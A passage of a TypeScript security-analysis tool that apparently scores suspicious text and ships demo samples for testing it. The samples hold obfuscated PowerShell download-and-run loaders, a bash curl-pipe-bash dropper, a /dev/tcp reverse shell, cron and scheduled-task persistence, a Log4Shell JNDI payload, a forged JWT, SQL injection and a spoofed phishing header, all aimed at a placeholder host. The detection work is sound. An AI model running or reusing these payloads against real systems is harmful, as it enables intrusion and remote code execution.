  findings.sort((a, b) => rank[a.severity] - rank[b.severity]);

  let riskScore = 0;
  for (const f of findings) {
    if (f.severity === 'critical') riskScore += 32;
    else if (f.severity === 'high') riskScore += 18;
    else if (f.severity === 'medium') riskScore += 9;
    else riskScore += 3;
  }
  riskScore = Math.min(100, riskScore);

  const verdict: TextAnalysisResult['verdict'] =
    riskScore >= 65 ? 'malicious' : riskScore >= 35 ? 'suspicious' : riskScore >= 12 ? 'caution' : 'clean';
  const verdictLabel =
    verdict === 'malicious'
      ? '高危恶意载荷'
      : verdict === 'suspicious'
        ? '高度可疑'
        : verdict === 'caution'
          ? '存在风险线索'
          : '未见明显恶意特征';

  const detectedKind = emailHeaderTrace
    ? '原始邮件头 (SMTP/MIME Headers)'
    : jwts.length > 0 && rawText.trim().startsWith('eyJ')
      ? 'JWT 认证令牌'
      : formattedJson
        ? 'JSON 日志 / 结构化数据'
        : detectScriptLanguage(deobf.finalText || rawText);

  return {
    id: `txt_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`,
    label,
    analyzedAt: new Date().toISOString(),
    charCount: rawText.length,
    byteLength: bytes.length,
    lineCount: rawText.split(/\r?\n/).length,
    entropy,
    detectedKind,
    hashes,
    rawText,
    layers: deobf.layers,
    finalText: deobf.finalText,
    riskScore,
    verdict,
    verdictLabel,
    findings,
    iocs,
    jwts,
    emailHeaderTrace,
    formattedJson,
  };
}

export const TEXT_DEMO_SAMPLES: Array<{ id: string; label: string; text: string }> = [
  {
    id: 'ps_obf',
    label: '多层混淆 PowerShell',
    text: (() => {
      const inner =
        `$a='ht';$b='tp://198.51.100.23:8080/';I\`E\`X (("{1}{0}" -f 'ject','New-Ob') Net.WebClient).DownloadString($a+$b+'stage2.ps1'); ` +
        `schtasks /create /tn "EdgeUpdateCore" /tr "powershell -w hidden -c whoami" /sc onlogon /f`;
      let bin = '';
      for (let i = 0; i < inner.length; i++) {
        bin += String.fromCharCode(inner.charCodeAt(i) & 0xff, (inner.charCodeAt(i) >> 8) & 0xff);
      }
      return `p^o^w^e^r^s^h^e^l^l.exe -NoP -NonI -W Hidden -EncodedCommand ${btoa(bin)}`;
    })(),
  },
  {
    id: 'ps_solver',
    label: 'Invoke-Obfuscation 静态求解',
    text: (() => {
      // Synthesize a realistic multi-stage Invoke-Obfuscation payload:
      // 1) $env:ComSpec[4,15,25]-join'' -> 'iex'
      // 2) Octal -split pipeline -> DownloadString('http://198.51.100.23:8080/beacon.ps1')
      const cmd = `(New-Object Net.WebClient).DownloadString('http://198.51.100.23:8080/beacon.ps1')`;
      const oct = Array.from(cmd, (c) => c.charCodeAt(0).toString(8)).join('z');
      return `&($env:ComSpec[4,15,25]-join'') (("${oct}" -split 'z' | % { [char][convert]::ToInt16($_, 8) }) -join '')`;
    })(),
  },
  {
    id: 'bash_rev',
    label: 'Bash 混淆反弹 Shell',
    text: `$'\\x63\\x75\\x72\\x6c'\${IFS}-fsSL\${IFS}http://198.51.100.23:8080/drop.sh\${IFS}|\${IFS}bash\n# Stage 2: bash -i >& /dev/tcp/198.51.100.23/4444 0>&1\n# Persistence: echo "*/5 * * * * root /tmp/.kworker" >> /etc/crontab`,
  },
  {
    id: 'web_jndi',
    label: 'Web 攻击 / Log4Shell + JWT',
    text: `POST /api/v1/login HTTP/1.1
Host: portal.corp.local
User-Agent: \${jndi:ldap://198.51.100.23:1389/Exploit}
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJzdXBlcmFkbWluIiwiZXhwIjoxOTAwMDAwMDAwfQ.
X-Forwarded-For: 203.0.113.45

{"username":"admin' UNION SELECT 1,password,3 FROM users--","cve":"CVE-2021-44228"}`,
  },
  {
    id: 'mail_hdr',
    label: '伪造钓鱼邮件头',
    text: (() => {
      const sb = new TextEncoder().encode('【紧急】2026年度薪酬调整确认明细表');
      let bin = '';
      for (let i = 0; i < sb.length; i++) bin += String.fromCharCode(sb[i]);
      return `Received: from mail-relay.evil-sender.net ([198.51.100.23]) by mx01.corp.local with ESMTPS id 4x9a1; Mon, 29 Dec 2026 09:14:22 +0800
Authentication-Results: mx01.corp.local; spf=fail (sender IP 198.51.100.23 is not authorized); dkim=fail; dmarc=fail
Return-Path: <bounce@mailer-promo-ru.net>
From: "CFO 财务总监" <cfo@corp.local>
Reply-To: finance-urgent@external-drop.xyz
To: hr@corp.local
Subject: =?UTF-8?B?${btoa(bin)}?=
Date: Mon, 29 Dec 2026 09:14:20 +0800`;
    })(),
  },
];
